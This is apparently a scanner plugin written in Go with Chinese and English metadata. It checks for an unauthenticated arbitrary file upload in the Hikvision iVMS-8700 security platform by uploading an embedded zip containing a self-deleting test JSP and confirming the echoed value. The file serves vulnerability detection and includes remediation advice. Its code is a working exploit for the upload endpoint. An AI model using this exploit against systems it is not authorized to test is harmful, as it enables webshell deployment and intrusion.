//go:build ignore

// @meta:Name=海康威视 iVMS-8700 getpic 接口任意文件上传漏洞
// @meta:Level=critical
// @meta:CVEId=
// @meta:Description=海康威视 iVMS-8700 综合安防管理平台的 /msp/home/upload.action;getPic 接口在未认证情况下接收 ipa 压缩包并解压到 /msp/upload/ios/<目录名>/ 下，未校验压缩包内的 JSP 等可执行文件，攻击者可上传含 JSP 的压缩包获得 webshell 执行权限。
// @meta:Description+=本 POC 上传一个内含 ceshi.jsp 的压缩包（JSP 仅计算打印 42965*40230 并自删除），随后访问该 JSP 验证回显确认漏洞。
// @meta:Solution=升级海康威视 iVMS-8700 至官方最新补丁版本；限制 /msp/home/upload.action 接口的外部访问；对上传解压目录禁用脚本执行并排查已落地的可疑文件。
// @meta:Lang=java
// @meta:Tags=fileupload
// @meta:Confidence=90
// @meta:TestDepth=single-domain
// @meta:DefaultLanguage=cn
// @meta:Name.en=Hikvision iVMS-8700 getpic Arbitrary File Upload
// @meta:Description.en=The /msp/home/upload.action;getPic endpoint of Hikvision iVMS-8700 accepts an ipa archive without authentication and extracts it under /msp/upload/ios/<name>/, without validating executable files such as JSP inside the archive, allowing webshell upload.
// @meta:Description.en+=This POC uploads an archive containing ceshi.jsp (which only prints 42965*40230 and deletes itself), then requests the JSP to confirm via the echoed value.
// @meta:Solution.en=Upgrade Hikvision iVMS-8700 to the latest official patch; restrict external access to /msp/home/upload.action; disable script execution in the upload extraction directory and audit for suspicious files.

package main

import (
	"math/rand"
	"strings"
	"time"

	"scan"
)

// zipPayload 为内含 ceshi.jsp 的 ipa 压缩包（上传服务解压后落在 web 目录，JSP 访问后自删除），Base64 携带、运行时还原为字节串
const zipPayload = "UEsDBBQAAAAAAHqmblcAAAAAAAAAAAAAAAALAAAAdGVzdDEvdGVzdC9QSwMEFAAAAAgABXjkVk0oP2r5AAAABBgAABQAAAB0ZXN0MS90ZXN0Ly5EU19TdG9yZe2YwUrDQBRF74wRArqYpct8gdA/iGUEl0LAtdZKXaRNKOo6f6b/4080mbmlLQ2h3bX0nizOhPcmeSQk8xgAZvw9HQGuHaaINu1gD8Z7Q5a+7iaHa3ygxBM87vGG86Cr/RbPbeVfWO7UX6MuZ6PivZrX6+Sh3Hnl/aSsJnxYfy//vw/D+dOj8uvPw2v5KZaLslrMwnsRQgghdjFc328ghBD7/4eMzukm2jBu6WRrjqMzOqeb4PaItnRCp7SjMzqnm2jD+1g6oVPa0RmdQwjRw1WU69b/x/AJCSEuDZP4wo8HNossG4HXcLZpBPqaABv3s+66sRoBIU6TFVBLAwQUAAAAAACSpm5XAAAAAAAAAAAAAAAAGAAAAHRlc3QxL3Rlc3QvUGV0cmVsSEQuYXBwL1BLAwQUAAAACADTpG5XpgvrG2QAAABqAAAAFAAAAHRlc3QxL3Rlc3QvY2VzaGkuanNwHchNCsJADAbQq7gpTFyEUqsgFZeuRU8Q9EMjYWacpu31+7N871KlwTkXjW4xtM35dNy3dXOoqYuYdj8ZhTXxTQ1BcjZ9iWuK/IE/IHYX/4aC/4De13uijAbfmoj4jUUI1FXXGVBLAwQUAAAAAAB0pm5XAAAAAAAAAAAAAAAABgAAAHRlc3QxL1BLAQI/ABQAAAAAAHqmblcAAAAAAAAAAAAAAAALACQAAAAAAAAAEAAIAAAAAAB0ZXN0MS90ZXN0LwoAIAAAAAAAAQAYAJzzr1X5FtoBAAAAAAAAAAAAAAAAAAAAAFBLAQI/ABQAAAAIAAV45FZNKD9q+QAAAAQYAAAUACQAAAAAAAAAgAAAACkAAAB0ZXN0MS90ZXN0Ly5EU19TdG9yZQoAIAAAAAAAAQAYAAC5GSxFrtkBAAAAAAAAAAAAAAAAAAAAAFBLAQI/ABQAAAAAAJKmblcAAAAAAAAAAAAAAAAYACQAAAAAAAAAMAAAAFQBAAB0ZXN0MS90ZXN0L1BldHJlbEhELmFwcC8KACAAAAAAAAEAGADQnSFw+RbaAQAAAAAAAAAAAAAAAAAAAABQSwECPwAUAAAACADTpG5XpgvrG2QAAABqAAAAFAAkAAAAAAAAACAACACKAQAAdGVzdDEvdGVzdC9jZXNoaS5qc3AKACAAAAAAAAEAGAD2qMt89xbaAQAAAAAAAAAAAAAAAAAAAABQSwECPwAUAAAAAAB0pm5XAAAAAAAAAAAAAAAABgAkAAAAAAAAABAAAAAgAgAAdGVzdDEvCgAgAAAAAAABABgAKnx7TvkW2gEAAAAAAAAAAAAAAAAAAAAAUEsFBgAAAAAFAAUA6wEAAEQCAAAAAA=="

func baseURL(raw string) string {
	scheme := scan.URLScheme(raw)
	hp := scan.RegexExtract(raw, "^[a-zA-Z][a-zA-Z0-9+.-]*://([^/?#]+)")
	if hp == "" {
		return ""
	}
	return scheme + "://" + hp
}
// randMark 生成长度为 n 的随机小写字母数字标记（n 需为 3 的倍数，保证 Base64 前缀可匹配）
func randMark(rnd *rand.Rand, n int) string {
	al := "abcdefghijklmnopqrstuvwxyz0123456789"
	b := make([]byte, n)
	for i := range b {
		b[i] = al[rnd.Intn(len(al))]
	}
	return string(b)
}

func main() {
	base := baseURL(scan.Flow.URL)
	if base == "" {
		return
	}
	rnd := rand.New(rand.NewSource(time.Now().UnixNano()))
	boundary := randMark(rnd, 18)
	filename := randMark(rnd, 6)
	zip := scan.Base64Decode(zipPayload)
	if len(zip) == 0 {
		return
	}
	body := "--" + boundary + "\r\n" +
		"Content-Disposition: form-data; name=\"type\"\r\n\r\n" +
		"ios\r\n" +
		"--" + boundary + "\r\n" +
		"Content-Disposition: form-data; name=\"file\"; filename=\"" + filename + ".ipa\"\r\n" +
		"Content-Type: None\r\n\r\n" +
		zip + "\r\n" +
		"--" + boundary + "--\r\n"
	resp := scan.HTTP("POST", base+"/msp/home/upload.action;getPic?&type=ios", map[string]string{
		"Content-Type": "multipart/form-data; boundary=" + boundary,
		"User-Agent":   "MicroMessenger",
	}, body)
	if resp.StatusCode == 0 {
		return
	}
	// 上传的 JSP 仅计算打印 42965*40230 并自删除，访问验证回显
	resp2 := scan.HTTP("GET", base+"/msp/upload/ios/"+filename+"/test1/test/ceshi.jsp", map[string]string{
		"User-Agent": "MicroMessenger",
	}, "")
	if resp2.StatusCode == 200 && strings.Contains(resp2.Body, "1728481950") {
		scan.Report(scan.VulnFinding{
			Name:     "海康威视 iVMS-8700 getpic 接口任意文件上传漏洞",
			Detail:   "海康威视 iVMS-8700 综合安防管理平台的 /msp/home/upload.action;getPic 接口在未认证情况下接收 ipa 压缩包并解压到 /msp/upload/ios/<目录名>/ 下，未校验压缩包内的 JSP 等可执行文件，攻击者可上传含 JSP 的压缩包获得 webshell 执行权限。",
			Evidence: "POST /msp/home/upload.action;getPic?&type=ios 上传含 JSP 的 ipa 压缩包，GET /msp/upload/ios/" + filename + "/test1/test/ceshi.jsp 回显 1728481950（该 JSP 访问后自删除）",
			Level:    "critical",
			URL:      resp2.URL,
		})
	}
}
